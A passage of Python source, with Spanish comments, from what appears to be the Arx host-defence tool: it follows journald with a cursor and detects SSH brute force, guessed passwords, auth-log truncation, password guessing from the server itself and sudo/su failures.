    t = threading.Thread(target=_follow_reader, args=(proc,), name="arx-journal", daemon=True)
    with _follow["lock"]:
        # G-N5 (0.1.2): en TODO arranque, no solo en follow_restart: el relanzado propio de _follow_drain dejaba las
        # líneas del viejo en la cola y el nuevo `journalctl` las releía desde el cursor del disco (que solo avanza al
        # consumir): líneas dobles y una fuerza bruta que contaba el doble
        _follow["lines"] = []
        _follow["cursor"] = None
        _follow["lost"] = 0
        _follow.update(proc=proc, started=time.monotonic(), on=True, thread=t, started_wall=time.time(),
                       last_at=None, paused_at=None, error=None)
    t.start()
    return True


def follow_stop() -> None:
    proc, _follow["on"] = _follow.get("proc"), False
    if proc is not None and proc.poll() is None:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
    _follow["proc"] = None


def follow_restart() -> bool:
    """Revisión G6: lo que el seguidor viejo dejó en la cola (y su cursor en memoria) se tira antes de relanzarlo: el
    nuevo `journalctl` relee desde el cursor del DISCO, que solo avanza al consumir, así que no se pierde nada; si se
    quedara, esas líneas saldrían dos veces y la fuerza bruta contaría el doble."""
    follow_stop()
    if _follow.get("lock") is not None:
        with _follow["lock"]:
            _follow["lines"] = []
            _follow["cursor"] = None
            _follow["lost"] = 0
    return follow_start()


def follow_status() -> dict:
    proc = _follow.get("proc")
    return {"on": bool(_follow["on"]), "alive": proc is not None and proc.poll() is None, "lost": _follow["lost"],
            "queued": len(_follow["lines"])}


def _journal_newest_ts() -> float | None:
    """La hora de la última línea que el journal tiene de los programas que sigue el seguidor."""
    out = recon._run(["journalctl", "--no-pager", "-q", "-o", "json", "-n", "1", *_LOCAL_AUTH_MATCH, *_svc_match(),
                      *_smbd_match(), *_LOCAL_AUTH_COMM, *_AUDITD_COMM, *_SSHD_COMM], timeout=10)
    newest = None
    for raw in textlines((out or "")):
        try:
            ts = _journal_time(json.loads(raw))
        except (ValueError, AttributeError):
            continue
        if ts is not None:
            newest = ts if newest is None else max(newest, ts)
    return newest


def follow_health(now: float | None = None, wall: float | None = None) -> dict:
    """Para el vigía de hilos del guardián (vitals): vivo = journalctl vivo y su lector también; atascado = el journal
    tiene líneas más nuevas que lo entregado tras FOLLOW_PROBE_S de silencio."""
    now = time.monotonic() if now is None else now
    wall = time.time() if wall is None else wall
    proc, t = _follow.get("proc"), _follow.get("thread")
    if _follow.get("on") and proc is None and _follow.get("paused_at") is not None \
            and now - _follow["paused_at"] < 2 * FOLLOW_RESTART_S:
        return {"alive": True, "idle_s": 0.0, "stale_s": None}   # parado a propósito (cola llena): vuelve solo
    if proc is None or proc.poll() is not None:
        return {"alive": False, "error": tr("journalctl ended")}
    if t is None or not t.is_alive():
        return {"alive": False, "error": _follow.get("error") or tr("its reading thread stopped")}
    idle = now - (_follow.get("last_at") or _follow.get("started") or now)
    if idle >= FOLLOW_PROBE_S and now - float(_follow.get("probed") or 0.0) >= FOLLOW_PROBE_S:
        _follow["probed"] = now
        newest = _journal_newest_ts()
        seen = _follow.get("last_ts") or _follow.get("started_wall") or wall
        if newest is not None and newest > seen + 5 and newest < wall - FOLLOW_PROBE_GRACE_S:
            return {"alive": False, "error": tr("stuck: the journal has lines the follower never delivered")}
    return {"alive": True, "idle_s": idle, "stale_s": None}


def _write_text_atomic(path, text: str) -> None:
    """Como config.write_json, para un texto (el cursor del journal): nombre de temporal único, 0600, fsync, rename."""
    try:
        config.write_file(path, text)
    except OSError as e:
        if not config.note_unwritable(path, e):
            raise


def _follow_drain() -> list[str] | None:
    """Lo que el seguidor juntó, ya filtrado como siempre; None si no hay seguidor sano (se lee por barrido)."""
    if not _follow["on"]:
        return None
    proc = _follow.get("proc")
    if proc is None or proc.poll() is not None:  # murió: se rearranca desde el cursor, y este barrido lee como antes
        if time.monotonic() - _follow["started"] >= FOLLOW_RESTART_S:
            follow_start()
        return None
    with _follow["lock"]:
        lines, _follow["lines"] = _follow["lines"], []
        lost, _follow["lost"] = _follow["lost"], 0
        last = _follow.get("cursor")
    if lost:  # la cola se llenó: lo perdido está en el journal, desde el cursor; se relee por barrido una vez
        follow_stop()
        _follow["on"] = True
        _follow["paused_at"] = time.monotonic()
        return None
    if lines and last:  # el cursor avanza solo con lo consumido: una caída no pierde nada
        where = _cursor_dir()          # con el disco en reposo, en /run (ver _cursor_dir)
        if where is not None:
            _write_text_atomic(where / "journal-sshd.cursor", last)
            treeops.remove(where / 'journal-sshd.fresh')
    now = time.monotonic()
    if _follow["match"] is not None and now - _follow["match_at"] >= FOLLOW_MATCH_S:   # B51: un servicio instalado después de arrancar el seguidor
        _follow["match_at"] = now
        if [*_svc_match(), *_smbd_match()] != _follow["match"]:
            follow_restart()   # desde el cursor recién guardado: lo que ese servicio ya escribió también llega
    return _sshd_entries_from(lines)


def _journal_sshd_lines(follow: bool = True) -> list[str] | None:
    """Líneas nuevas de sshd según journald, o None si aquí no se puede.

    Mejor que el fichero: un `logger` de cualquier usuario no las falsifica, y en Debian 12 o una instalación mínima
    no existe auth.log. `_COMM` sí se puede imitar (prctl): por eso cada entrada se mira con su `_EXE` (_sshd_entries).

    El cursor inicial se toma con el MISMO filtro: journalctl avanza dos pasos desde el cursor, y
    si este no casa con el filtro se come la primera línea que sí casa (era justo el `Accepted`).
    """
    if not (runcmd.tool("journalctl") and os.path.exists(JOURNAL_SOCKET)):
        return None
    if follow and (got := _follow_drain()) is not None:
        return got
    if _journal_hold["on"]:
        return None
    base = ["journalctl", "--no-pager", "-q", "-o", "cat"]
    match = [*_LOCAL_AUTH_MATCH, *_svc_match(), *_smbd_match(), *_SSHD_COMM, *_LOCAL_AUTH_COMM]
    where = _cursor_dir()
    if where is None:
        return None
    cursor = where / "journal-sshd.cursor"
    fresh = where / "journal-sshd.fresh"  # sshd aún no había escrito nada
    try:
        if not cursor.exists() and not fresh.exists():  # arrancar al final: sin re-emitir la historia
            r = runcmd.run([*base, "-n", "1", "--show-cursor", *match],
                               capture_output=True, text=True, errors="replace", timeout=15)
            if r.returncode != 0 and (r.stderr or "").strip():
                return None
            m = re.search(r"^-- cursor: (.+)$", r.stdout or "", re.M)
            config.write_file(cursor if m else fresh, m.group(1) if m else "")
            return []
        # el cursor lo escribe Arx, no journalctl (--cursor-file): en los directorios de Arx no escribe otro programa
        last = textread(cursor, encoding="utf-8", errors="replace").strip() if cursor.exists() else ""
        r = runcmd.run(["journalctl", "--no-pager", "-q", "-o", "json", *([f"--after-cursor={last}"] if last else []), *match],
                           capture_output=True, text=True, errors="replace", timeout=15)
    except (OSError, subprocess.TimeoutExpired):
        return None
    if r.returncode != 0 and (r.stderr or "").strip():
        treeops.remove(cursor)  # cursor inválido, journal rotado o systemd < 242
        treeops.remove(fresh)
        return None
    if at := _last_cursor(r.stdout or ""):
        try:
            _write_text_atomic(cursor, at)
        except OSError as err:   # sin apuntar hasta dónde se leyó, no se da por leído: la vuelta siguiente lo trae
            vitals.swallowed("sensors._journal_sshd_lines", err)
            return None
        treeops.remove(fresh)
    return _sshd_entries(r.stdout or "")


def _last_cursor(out: str) -> str | None:
    """El cursor de la última entrada de `journalctl -o json`."""
    for raw in reversed(textlines(out)):
        try:
            at = json.loads(raw).get("__CURSOR")
        except (ValueError, AttributeError):
            continue
        if isinstance(at, str) and at.strip():
            return at.strip()
    return None


_journal_hold = {"on": False}


def hold_journal(on: bool) -> None:
    """Con un apagado en curso, el diario no se lee (journalctl abriría /var/log, que se va a desmontar)."""
    _journal_hold["on"] = bool(on)


def _cursor_dir():
    """Dónde va el cursor de journalctl (hasta dónde leyó Arx): en el
    directorio de estado; con el disco en reposo, en /run/arx, empezando por el del directorio de estado (solo se lee).
    Al volver el disco, el de /run pasa al directorio de estado, y se sigue desde él: nada se lee dos veces ni se
    pierde."""
    run = config.run_dir()
    if config.disk_resting():
        if run is None:
            return None
        try:
            os.makedirs(run, mode=0o700, exist_ok=True)
            if not (run / "journal-sshd.cursor").is_file() and not (run / "journal-sshd.fresh").is_file():
                state = config.existing_state_dir()
                seed = state / "journal-sshd.cursor" if state is not None else None
                if seed is not None and seed.is_file():
                    _write_text_atomic(run / "journal-sshd.cursor", textread(seed, encoding="utf-8", errors="replace"))
                elif state is not None and (state / "journal-sshd.fresh").is_file():
                    _write_text_atomic(run / "journal-sshd.fresh", "")
        except OSError:
            return None
        return run
    if run is not None and ((run / "journal-sshd.cursor").is_file() or (run / "journal-sshd.fresh").is_file()):
        state = config.state_dir()
        try:
            if (run / "journal-sshd.cursor").is_file():
                _write_text_atomic(state / "journal-sshd.cursor",
                                   textread((run / "journal-sshd.cursor"), encoding="utf-8", errors="replace"))
                treeops.remove(state / 'journal-sshd.fresh')
            else:
                _write_text_atomic(state / "journal-sshd.fresh", "")
            (run / "journal-sshd.cursor").unlink(missing_ok=True)
            (run / "journal-sshd.fresh").unlink(missing_ok=True)
        except OSError:
            return None                   # el de /run se queda: la vuelta siguiente lo intenta otra vez
    return config.state_dir()


def _note_login(name: str, verified: bool) -> None:
    """0.1.3: the accounts remember when each one logged in for the last time (an old one that comes back)."""
    try:
        from arx.modules import users
        users.note_login(name, verified)
    except Exception as _err:  # noqa: BLE001 — what the accounts remember never stops the sensor
        vitals.swallowed("sensors._note_login", _err)


FILE_LATE_S = 0.3


def read_auth_log(now: float | None = None) -> list[dict]:
    """Ráfagas de fallos de autenticación (sshd) y truncado del log de autenticación.

    La ventana es por IP de origen: un atacante que prueba muchos usuarios desde la
    misma IP sigue contando. El usuario atacado NO se toca automáticamente (Tier 1
    bloquea la IP; la rotación de credenciales es Tier 2).
    """
    path = next((p for p in AUTH_LOGS if os.path.exists(p)), None)
    lines, tampered = _tail_new(path, "authlog") if path else ([], False)
    vanished = _log_vanished(path)
    journal = _journal_sshd_lines()
    heard, given, loose = None, {}, []
    if journal is not None:
        lines = journal  # el fichero sigue vigilándose solo para detectar que lo vacían
        if authaudit.running():
            authaudit.stop()
        lines = authaudit.untold(lines)
    else:  # sin journald: lo que el núcleo atribuye a sshd en su auditoría (B63) y, si por ahí no llega, el fichero
        heard = authaudit.take()
        if heard is None and path is None:
            return [vanished] if vanished else []
        if path and heard and any(a and a["method"] == "publickey" for _line, a in heard["ssh"]):
            time.sleep(FILE_LATE_S)   # la huella de esa llave solo la trae el fichero, que syslog escribe un poco después
            more, again = _tail_new(path, "authlog")
            lines, tampered = [*lines, *more], tampered or again
        lines = [m for m in (_file_sshd_message(line) for line in lines) if m is not None]
    if heard is not None:
        loose = authaudit.with_file(heard["ssh"], [a for m in lines if AUTH_OK_RE.match(m) and (a := parse_accepted(m))])
        lines, given = [line for line, _a in heard["ssh"]], {line: a for line, a in heard["ssh"] if a}
        _local_auth.extend(heard["local"][:max(0, _LOCAL_AUTH_MAX - len(_local_auth))])
    # M3: verificado solo lo que el journal (o la auditoría) atribuye a sshd por su binario; en el fichero escribe cualquiera
    verified = heard is not None or (journal is not None and _journal_verified[0])
    # C2-4: la ventana de los fallos con el tiempo observado (obstime.steady): adelantar la pared no la vacía
    from arx import obstime
    now = now if now is not None else obstime.steady()
    events: list[dict] = [vanished] if vanished else []
    if tampered:
        events.append({
            "sev": "high", "kind": "log_tamper",
            "detail": tr("{path} was truncated (same inode, smaller size)", path=path),
            "fp_key": f"log_tamper|{path} fue truncado (mismo inode, tamaño menor)",
            "why": tr("emptying the authentication log is anti-forensic: someone is wiping traces"),
        })
    if journal is None:   # los del journal ya están, cada uno con su proceso
        from arx.modules import accessbook
        for a in [*given.values(), *loose] if heard is not None else \
                [a for m in lines if AUTH_OK_RE.match(m) and (a := parse_accepted(m))]:
            accessbook.note_access(a, "file" if heard is None or a in loose else "audit")
    for a in loose:   # solo lo dice el fichero: se avisa, y no toca ninguna cuenta de fallos
        events.append(login_finding(f"{a['user']}@{a['origin']}", access=a))
        _note_login(a["user"], False)
    win = _prune(_win_read("auth", {}), now, AUTH_WINDOW_S)
    slow_raw = _win_read("auth_slow", {})
    slow = _slow_prune(slow_raw, now)   # B105: la memoria de 24 h
    slow_changed = len(slow) != len(slow_raw or {})
    for line in lines:
        ok = AUTH_OK_RE.match(line)
        if ok:
            access = given.get(line) or parse_accepted(line)
            if not access or (access["user"], access["origin"]) != (ok.group(1), ok.group(2)):
                access = {}  # casó con «Accepted» pero no es la línea entera de sshd de esa cuenta: sin identidad
            elif vouched(line):
                access["vouched"] = True   # 0.1.2 (S3): del sshd de root en su unidad, según el journal
            events.append(login_finding(f"{ok.group(1)}@{ok.group(2)}", access=access))
            _note_login(ok.group(1), verified)
            # B105: la dirección queda como «conocida» para el detector lento si la base SELLADA conoce ese
            # cuenta@origen, o si entró con LLAVE (una llave no se adivina; una oficina nueva entra con llave desde el
            # primer día). Una contraseña aceptada desde un origen que la base no conoce no basta: el atacante que entra
            # una vez con una contraseña débil (el bot del señuelo) no se gana con eso que su fuerza bruta lenta desde
            # ahí quede en aviso (revisión de seguridad de 0.1.1.1)
            # M3 (revisión de la pista de respuesta): nunca desde un fichero de syslog: cualquier cuenta escribe en él
            # un «Accepted publickey … from <su IP>» con `logger`
            if verified and (f"{ok.group(1)}@{ok.group(2)}" in _baseline_logins() or access.get("method") == "publickey"):
                s_ok = slow.setdefault(ok.group(2), {"t": now, "h": {}, "users": {}, "invalid": {}})
                s_ok["ok"], s_ok["t"], s_ok["touched"] = now, now, True
                if access.get("method") == "publickey":   # A1: la cuenta que ese origen usa de verdad
                    s_ok["oku"] = sorted({*(s_ok.get("oku") or []), str(ok.group(1))[:SLOW_NAME_LEN]})[:4]
            # Las llaves que esa misma conexión probó y sshd rechazó antes de aceptar una (un agente con varias llaves,
            # LogLevel VERBOSE) no son intentos: se descuentan de las dos memorias (revisión de 0.1.1.1: con cuatro
            # llaves, tres entradas en diez minutos bloqueaban al propio administrador)
            if access.get("port"):
                _discount_key_fails(win, slow, ok.group(2), str(access["port"]), now)
            # Una contraseña que entra justo después de una ráfaga de fallos desde el mismo sitio es una contraseña
            # adivinada (servidor de pruebas: `test` desde una IP externa tras 6 fallos; `backup` desde la IP del propio
            # servidor tras ~40). Con llave no: una llave no se adivina.
            # sshd escribe cada fallo tras su retardo (~2 s): con la ráfaga en curso, fallos que empezaron antes
            # llegan DESPUÉS del acceso bueno. Por eso el acceso con contraseña queda anotado en la ventana y se juzga
            # también al final de la lectura, con todos los fallos de este lote (lab de fuerza bruta desde dentro).
            w = win.setdefault(ok.group(2), {"t": now, "fails": 0, "users": {}})
            if access.get("port"):   # esa conexión entró: nunca se culpa de una ráfaga
                w["accepted"] = (w.get("accepted") or [])[-63:] + [str(access["port"])]
            if access.get("method") in ("password", "keyboard-interactive"):
                w.setdefault("ok", {}).setdefault(ok.group(1), now)
            continue
        m = AUTH_TRY_RE.search(line)
        pre = None if m else next((x for rx in AUTH_PREAUTH_RES if (x := rx.match(line))), None)
        if not m and not pre:
            m = AUTH_FAIL_RE.search(line)  # la forma de siempre, por si sshd la escribe sin puerto/ssh2
            if not m:
                continue
        user, ip = (m or pre).group(1), (m or pre).group(2)
        port = (m or pre).group(3) if (m or pre).re.groups >= 3 else None
        e = win.setdefault(ip, {"t": now, "fails": 0, "users": {}})
        conns = e.setdefault("conns", {})
        new_conn = port is not None and port not in conns   # la primera línea de esa conexión
        if pre is not None:
            if port in conns:
                continue  # esa conexión ya contó
            conns[port] = "pre"  # cuenta una vez; la primera credencial rechazada de esa conexión no suma otra
        elif port is not None and conns.get(port) == "pre":
            conns[port] = "try"
            continue
        elif port is not None:
            conns[port] = "try"
        while len(conns) > AUTH_CONNS_MAX:
            conns.pop(next(iter(conns)))
        e["t"], e["fails"] = now, e["fails"] + 1
        e["users"][user] = e["users"].get(user, 0) + 1
        keyfail = bool(_KEY_FAIL_RE.match(line)) and port is not None
        if keyfail:
            kf = e.setdefault("keyfails", {})
            kf[port] = int(kf.get(port) or 0) + 1
            while len(kf) > AUTH_KEYFAILS_MAX:
                kf.pop(next(iter(kf)))
            if not _INVALID_USER_RE.search(line):
                e["key_at"] = now   # una llave de una cuenta que existe: puede ser el administrador a punto de entrar
        else:
            e.pop("key_at", None)
        _slow_note(slow, ip, user, bool(_INVALID_USER_RE.search(line)), now, new_conn, port if keyfail else None,
                   src_port=port)
    fired = []
    own = None
    burst_now: set = set()   # las direcciones cuya ráfaga se avisa en este lote
    for ip, e in win.items():   # los fallos de la ventana: los de antes y los que llegan justo después (retardo de sshd)
        for user, at in list((e.get("ok") or {}).items()):
            if now - at <= GUESSED_LATE_S and e.get("fails", 0) >= GUESSED_AFTER \
                    and user not in (e.get("guessed") or []):
                e.setdefault("guessed", []).append(user)
                events.append(_ssh_guessed(user, ip, e))
            if now - at > GUESSED_LATE_S:
                e["ok"].pop(user, None)
    for ip, e in win.items():
        if e["fails"] >= AUTH_THRESHOLD and not e.get("fired") and e.get("key_at") and not e.get("key_waited") \
                and now - float(e["key_at"]) <= KEY_LATE_S \
                and e["fails"] - sum(int(n) for n in (e.get("keyfails") or {}).values()) < AUTH_THRESHOLD:
            # la ráfaga son llaves rechazadas de cuentas que existen y la última acaba de llegar: el «Accepted» de esa
            # conexión puede estar en el lote siguiente (revisión de corrección). Se espera un lote, y solo uno
            e["key_waited"] = True
            continue
        # R1 (revisión de la pista de respuesta): la ráfaga vuelve a avisar cada vez que sus fallos doblan el escalón
        # anterior. Antes avisaba una vez por ventana dando por hecho que se había bloqueado; si no se bloqueó (un
        # origen conocido, el techo lleno), el atacante seguía sin que nada se volviera a mirar. La huella cambia con los
        # fallos, y lo que ya está bloqueado no se bloquea dos veces (response._already_blocked)
        again = e.get("fired") and e["fails"] >= int(e.get("next") or 2 * AUTH_THRESHOLD)
        if e["fails"] >= AUTH_THRESHOLD and (not e.get("fired") or again):
            e["next"] = 2 * int(e.get("next") or AUTH_THRESHOLD) if e.get("fired") else 2 * AUTH_THRESHOLD
            e["fired"] = True  # una alerta por IP y escalón; la dedup de response hace el resto
            burst_now.add(ip)
            user = max(e["users"], key=e["users"].get)
            own = own if own is not None else _own_addresses()
            if ip in own and (inside := internal_bruteforce(ip, e, user)):
                fired += inside
                continue
            fired.append({
                "sev": "high", "kind": "auth_bruteforce",
                "detail": tr("{fails} authentication failures from {ip} (most tried user: {user})",
                             fails=e['fails'], ip=ip, user=user_label(user)),
                "fp_key": f"auth_bruteforce|{e['fails']} fallos de autenticación desde {ip} "
                          f"(usuario más probado: {user})",
                "why": tr("brute force against the remote access service"),
                # 02-H3: lo contado es la prueba; A1: qué cuentas probó, cuáles no existen, y si desde ahí se entra
                "target": {"ip": ip, "user": user, "fails": e["fails"],
                           "users": sorted(e["users"])[:SLOW_NAMES_MAX],
                           "invalid_users": sorted((slow.get(ip) or {}).get("invalid") or {})[:SLOW_NAMES_MAX],
                           **_known_of(slow.get(ip))},
            })
    # B105: lo lento. Solo las IP de las que llegó algo en este lote, y como mucho una vez por hora cada una; la
    # ráfaga de arriba, si la hubo, ya se avisó (el mismo origen con la huella de la ráfaga)
    batch_ips = []
    blocked = _blocked_now()
    for ip, s in slow.items():
        if not s.pop("new", False):
            continue
        batch_ips.append(ip)
        if ip in burst_now or ((win.get(ip) or {}).get("fired") and blocked(ip)):
            continue   # su ráfaga se acaba de avisar (la respuesta va con ella), o ya está bloqueada: no se avisa dos veces
        # R1: si su ráfaga no se bloqueó (un origen conocido, el techo lleno), lo lento la sigue mirando
        reasons = _slow_reasons(s)
        if not reasons or (s.get("fired") and 0 <= now - float(s["fired"]) < SLOW_REFIRE_S):
            continue
        s["fired"] = now
        own = own if own is not None else _own_addresses()
        if ip in own:   # desde este mismo servidor: lo que hay que parar es el programa, no la dirección
            users = s.get("users") or {}
            fails, _conns, _span = _slow_totals(s)
            e = {"fails": fails, "users": {u: int(v[0]) for u, v in users.items()},
                 "conns": (win.get(ip) or {}).get("conns") or {}, "accepted": (win.get(ip) or {}).get("accepted") or []}
            fired += internal_bruteforce(ip, e, max(users, key=lambda u: int(users[u][0])) if users else "?")
            continue
        fired.append(_slow_finding(ip, s, reasons, now))
    if batch_ips:   # H21: la campaña repartida entre muchas direcciones, cada una por debajo de su umbral
        own = own if own is not None else _own_addresses()
        fired += campaign_findings(slow, win, batch_ips, now, own)
    for f in events + fired:   # C1/M3: lo automático por volumen, y de qué fuente viene
        t = f.get("target") if isinstance(f.get("target"), dict) else None
        if t is not None and f.get("kind") in ("auth_bruteforce", "credential_guessed") and t.get("ip"):
            t["volume"] = True
            if f.get("kind") == "credential_guessed":
                t.setdefault("users", sorted(((win.get(t["ip"]) or {}).get("users") or {}))[:SLOW_NAMES_MAX])
            if not verified:
                t["log_file"] = True
                t.pop("known", None)
                t.pop("key_users", None)
    _win_write("auth", win, force=bool(fired))
    if slow_changed or any(s.get("touched") for s in slow.values()):
        for s in slow.values():
            s.pop("touched", None)
        _win_write("auth_slow", _slow_prune(slow, now))   # acotada también con lo de este lote
    return events + fired + local_auth_findings(now)


GUESSED_AFTER = 5   # fallos desde un mismo sitio antes de un acceso con contraseña: a partir de aquí, adivinada
GUESSED_LATE_S = 15  # lo que se espera a los fallos que sshd escribe tarde (cada uno tras su retardo de ~2 s)
GUESSED_SAME_ACCOUNT = 3   # fallos contra la misma cuenta para llamarla adivinada «desde dentro» (inequívoca)


def _ssh_guessed(user: str, ip: str, w: dict) -> dict:
    # «desde dentro» (inequívoco) solo si los fallos fueron contra ESA cuenta y no hay un proxy local delante de sshd
    # (sslh, stunnel, haproxy: todo el SSH llega desde 127.0.0.1 y los fallos de otros no adivinan esta contraseña)
    internal = ip in _own_addresses() and (w.get("users") or {}).get(user, 0) >= GUESSED_SAME_ACCOUNT \
        and not local_ssh_proxies()
    return {"sev": "crit", "kind": "credential_guessed",
            "detail": tr("{user} logged into {service} from {ip} right after {n} failed attempts from there",
                         user=user, service="SSH", ip=ip, n=w.get("fails", 0)),
            "why": tr("a password that was guessed: whoever tried it is now inside with that account. "
                      "Change that password and close its sessions"),
            "target": {"ip": ip, "user": user, "service": "ssh", "fails": w.get("fails", 0),
                       **({"internal": True} if internal else {})},
            "fp_key": f"credential_guessed|ssh|{user}|{ip}"}


def _known_services() -> set:
    """Los servicios que ya estaban al sellar: lo suyo es del administrador (un proxy, un túnel de gestión)."""
    try:
        from arx.modules import baseline
        return set(((baseline.load() or {}).get("sets") or {}).get("services") or [])
    except Exception:  # noqa: BLE001
        return set()


def _own_addresses() -> set[str]:
    from arx.modules import recon
    return {a.removeprefix("::ffff:") for a in recon.local_ips()} | {"127.0.0.1", "::1"}


def _baseline_logins() -> set[str]:
    """Los `cuenta@origen` que la base SELLADA conoce; vacío mientras aprende o sin base."""
    try:
        from arx.modules import baseline
        b = baseline.load() or {}
        if not (b.get("meta") or {}).get("sealed"):
            return set()
        return {str(x) for x in (b.get("sets") or {}).get("login_users") or []}
    except Exception:  # noqa: BLE001
        return set()


def self_ssh_clients() -> dict[int, set[int]]:
    """Procesos de ESTE host conectados al sshd de este mismo host: {pid: {puertos de origen}}. Un cliente de SSH
    hacia uno mismo es raro; uno que además acumula contraseñas fallidas es quien ataca desde dentro."""
    from arx.modules import recon, response
    own, ssh = _own_addresses(), set(response.ssh_ports())
    inodes: dict[str, int] = {}
    for c in recon.collect_connections():
        if c.get("remote_port") in ssh and str(c.get("remote_ip") or "").removeprefix("::ffff:") in own \
                and str(c.get("inode") or "0") != "0":
            inodes[str(c["inode"])] = int(c.get("local_port") or 0)
    if not inodes:
        return {}
    out: dict[int, set[int]] = {}
    seen: set[str] = set()
    for pid in sorted(recon._proc_pids()):
        found = recon._socket_inodes(pid)
        if found and (hit := found & inodes.keys()):
            out[pid] = {inodes[i] for i in hit}
            seen |= hit
    if inodes.keys() - seen:   # G7: el cliente nació a mitad del barrido (no está en la foto): solo lo nuevo
        from arx.modules import proctable
        for pid in proctable.new_pids():
            found = recon._socket_inodes(pid)
            if found and (hit := found & inodes.keys()):
                out[pid] = {inodes[i] for i in hit}
    return out


def _listen_inodes() -> set[str]:
    out: set[str] = set()
    for path in ("/proc/net/tcp", "/proc/net/tcp6"):
        try:
            with open(path, encoding="ascii", errors="replace", newline="\n") as f:
                next(f, None)
                for line in f:
                    p = line.split()
                    if len(p) > 9 and p[3] == "0A":
                        out.add(p[9])
        except OSError:
            continue
    return out


def _listens(pid: int) -> bool:
    """¿Tiene ese proceso algún socket en escucha? Un proxy delante de sshd escucha; quien adivina contraseñas no."""
    from arx.modules import recon
    return bool((recon._socket_inodes(pid) or set()) & _listen_inodes())


def local_ssh_proxies() -> list[int]:
    """Los procesos que escuchan y a la vez hablan con nuestro sshd (sslh, stunnel, haproxy, cloudflared…)."""
    try:
        return [pid for pid in self_ssh_clients() if _listens(pid)]
    except Exception:  # noqa: BLE001 - sin saberlo, como si hubiera uno: nada se da por inequívoco
        return [0]


def internal_bruteforce(ip: str, e: dict, user: str) -> list[dict]:
    """Fuerza bruta contra el SSH de este servidor DESDE este servidor (servidor de pruebas, 8-dic: el bot, corriendo
    como `test`, probó ~70 contraseñas contra la IP privada del propio servidor y entró como `backup`). Bloquear
    la IP sería bloquearse a sí mismo; lo que hay que parar es el proceso que ataca. Se busca por sus conexiones a
    nuestro sshd (las de la ráfaga siguen abiertas mientras prueba) y se atribuye a la cuenta con la que se ENTRÓ.
    Sin el proceso (ya terminó), se avisa crítico igualmente: alguien de dentro está probando contraseñas."""
    from arx.modules import execwatch, response
    # Solo quien tiene abierta una de LAS conexiones que fallaron (su puerto de origen está en la ventana) y ninguna que
    # entrara; nunca un proceso que escucha (un proxy delante de sshd), nunca Arx. Revisión de seguridad de rc8:
    # culpar a cualquier cliente SSH local dejaba que un usuario hiciera bloquear el túnel o el rsync de otro.
    failed = {str(p) for p, how in (e.get("conns") or {}).items() if how in ("pre", "try")}
    accepted = {str(p) for p in (e.get("accepted") or [])}
    pids = [p for p, ports in self_ssh_clients().items()
            if {str(x) for x in ports} & failed and not {str(x) for x in ports} & accepted
            and not response._is_own_process(p) and not _listens(p)]
    services = _known_services()
    groups: dict[tuple, list[int]] = {}
    contexts: dict[tuple, dict] = {}
    for pid in pids:
        try:
            exe = os.readlink(f"/proc/{pid}/exe")
        except OSError:
            continue
        ctx = _tool_context(pid, {"category": "brute", "sev": "crit", "unambiguous": True,
                                  "why": tr("it is guessing passwords against this server's own SSH")}, services)
        if ctx.get("skip"):
            continue
        key = (exe, ctx.get("user"), ctx.get("unit"))
        groups.setdefault(key, []).append(pid)
        contexts.setdefault(key, ctx)
    out = []
    for key, ps in sorted(groups.items(), key=lambda kv: str(kv[0])):
        exe, ctx = key[0], contexts[key]
        ps = sorted(ps)[:16]
        births = {str(p): st[1] for p in ps if (st := execwatch._stat(p))}
        out.append({
            "sev": ctx["sev"], "kind": "attack_tool",
            "detail": tr("password guessing against this server's own SSH from inside: {exe} (pid {v}, {who}), "
                         "{fails} failures from {ip} (most tried user: {user})", exe=exe, v=", ".join(map(str, ps)),
                         who=ctx["who"], fails=e["fails"], ip=ip, user=user_label(user)),
            "why": tr("no service and no normal account tries passwords against its own server: a program here is "
                      "attacking (to reach other accounts, or other machines from this one)"),
            "target": {"exe": exe, "pids": ps, "category": "brute", "user": ctx.get("user"),
                       "context": ctx["context"], "unambiguous": ctx["unambiguous"], "internal": True, "ip": ip,
                       **({"births": births} if births else {}),
                       **({"unit": ctx["unit"]} if ctx.get("unit") else {}),
                       **({"alert_only": True, "alert_reason": ctx["alert_reason"]} if ctx.get("alert_reason")
                          else {})},
            "fp_key": f"attack_tool|brute|{exe}|{ctx.get('user') or '?'}"})   # el mismo ssh desde otra cuenta es otro
    if out:
        return out
    if local_ssh_proxies():   # con un proxy delante de sshd, lo de 127.0.0.1 es de fuera: la fuerza bruta de siempre
        return []
    return [{"sev": "crit", "kind": "auth_bruteforce",
             "detail": tr("{fails} authentication failures from {ip}, an address of this same server (most tried "
                          "user: {user}): a program here is guessing passwords", fails=e["fails"], ip=ip, user=user),
             "why": tr("no service and no normal account tries passwords against its own server; the program had "
                       "already closed its connections when Arx looked"),
             "target": {"ip": ip, "user": user, "internal": True, "fails": e["fails"]},
             "fp_key": f"auth_bruteforce|interna|{ip}|{user}"}]


SUDO_FAIL_RE = re.compile(r"^\s*([a-z_][a-z0-9_.-]{0,31}\$?) : (\d+) incorrect password attempts? ;.*?\bUSER=(\S+) ;")
SUDO_DENY_RE = re.compile(r"^\s*([a-z_][a-z0-9_.-]{0,31}\$?) : (?:user NOT in sudoers|user NOT authorized on host|"
                          r"command not allowed) ;.*?\bUSER=(\S+) ;")
SU_FAIL_RE = re.compile(r"^FAILED SU \(to (\S+)\) ([a-z_][a-z0-9_.-]{0,31}\$?) on (\S+)")
LOCAL_AUTH_THRESHOLD = 3   # contraseñas mal escritas por una persona en la ventana: menos es un despiste


def _service_account(user: str) -> bool:
    """Una cuenta de servicio (www-data, postgres…): nadie escribe su contraseña; si intenta sudo/su, es lo que hace
    quien acaba de entrar por una aplicación."""
    import pwd
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        return False
    return pw.pw_uid != 0 and (pw.pw_uid < 1000 or pw.pw_shell.endswith(("nologin", "/false")))


def local_auth_findings(now: float | None = None) -> list[dict]:
    """W7: fallos de sudo y su (del journal, con el `_EXE` de verdad). Una cuenta de servicio que lo intenta → high; una
    persona fuera de sudoers → med; contraseñas mal escritas → med a partir de LOCAL_AUTH_THRESHOLD en la ventana."""
    now = now if now is not None else time.time()
    pending, _local_auth[:] = list(_local_auth), []
    win = _prune(_win_read("local_auth", {}), now, AUTH_WINDOW_S)
    out = []
    for comm, msg in pending:
        if (m := SUDO_FAIL_RE.match(msg)):
            user, n, to, how = m.group(1), int(m.group(2)), m.group(3), "sudo"
        elif (m := SUDO_DENY_RE.match(msg)):
            user, n, to, how = m.group(1), 0, m.group(2), "sudo-denied"
        elif comm == "su" and (m := SU_FAIL_RE.match(msg)):
